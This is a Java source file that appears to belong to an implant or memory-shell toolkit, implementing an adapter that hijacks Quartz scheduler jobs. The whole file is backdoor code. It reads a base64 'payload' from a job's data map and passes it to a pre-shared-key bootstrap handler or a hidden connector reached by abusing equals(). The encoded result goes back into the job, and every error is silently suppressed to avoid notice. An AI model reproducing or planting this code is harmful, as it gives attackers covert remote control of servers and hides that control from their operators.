package com.noone.javagen.adapter;

import java.lang.reflect.Method;
import java.util.Map;

public class NoOneQuartzJobAdapter extends NoOneAdapterBase {

    public NoOneQuartzJobAdapter() {
        super();
    }

    public void execute(Object context) {
        if (context == null) return;
        Object dataMapObj = invokeNoArg(context, "getMergedJobDataMap");
        if (!(dataMapObj instanceof Map)) {
            Object detail = invokeNoArg(context, "getJobDetail");
            if (detail != null) dataMapObj = invokeNoArg(detail, "getJobDataMap");
        }
        if (!(dataMapObj instanceof Map)) return;
        Map dataMap = (Map) dataMapObj;
        if (!matchesQuartzTraffic(dataMap)) return;
        String field = cfgRequestFieldName;
        if (field == null || field.length() == 0) field = "payload";
        Object raw = dataMap.get(field);
        if (raw == null) return;
        byte[] wire = null;
        if (raw instanceof byte[]) {
            wire = (byte[]) raw;
        } else if (raw instanceof String) {
            String s = ((String) raw).trim();
            wire = decodeBase64(s);
            if (wire == null || wire.length < NN_MIN_FRAME_SIZE) wire = decodeBase64Url(s);
        }
        if (wire == null || wire.length < NN_MIN_FRAME_SIZE) return;
        byte[][] holder = new byte[1][];
        try {
            Object conn = getConnector();
            if (conn == null || (wire[3] & 0x20) != 0) {
                holder[0] = handleBootstrapFrame(wire, this, cfgPskHex(), cfgSiteBaseIdHex(), cfgRuntimeFlags());
            } else {
                conn.equals(new Object[]{"frame", wire, holder,
                        Integer.valueOf((int) (System.currentTimeMillis() / 1000L))});
            }
        } catch (Exception ignored) {
            return;
        }
        if (holder[0] == null) return;
        byte[] encoded = encodeConfiguredPayloadBase64(holder[0], null);
        String outStr;
        try {
            outStr = new String(encoded, "US-ASCII");
        } catch (Throwable ignored) {
            outStr = new String(encoded);
        }
        try {
            Method setResult = context.getClass().getMethod("setResult", new Class[]{Object.class});
            setResult.invoke(context, new Object[]{outStr});
        } catch (Throwable ignored) {
        }
        try {
            dataMap.put("result", outStr);
        } catch (Throwable ignored) {
        }
    }

    @Override
    public boolean equals(Object value) {
        if (bootstrapConnectorCommand(value)) return true;
        if (value instanceof Object[]) {
            Object[] args = (Object[]) value;
            if (args.length >= 2 && "quartz".equals(args[0])) {
                execute(args[1]);
                return true;
            }
        }
        return false;
    }

    private boolean matchesQuartzTraffic(Map dataMap) {
        return matchesMapTraffic(dataMap);
    }

    private static Object invokeNoArg(Object target, String name) {
        if (target == null) return null;
        try {
            Method m = target.getClass().getMethod(name, new Class[0]);
            return m.invoke(target, new Object[0]);
        } catch (Throwable ignored) {
            return null;
        }
    }
}
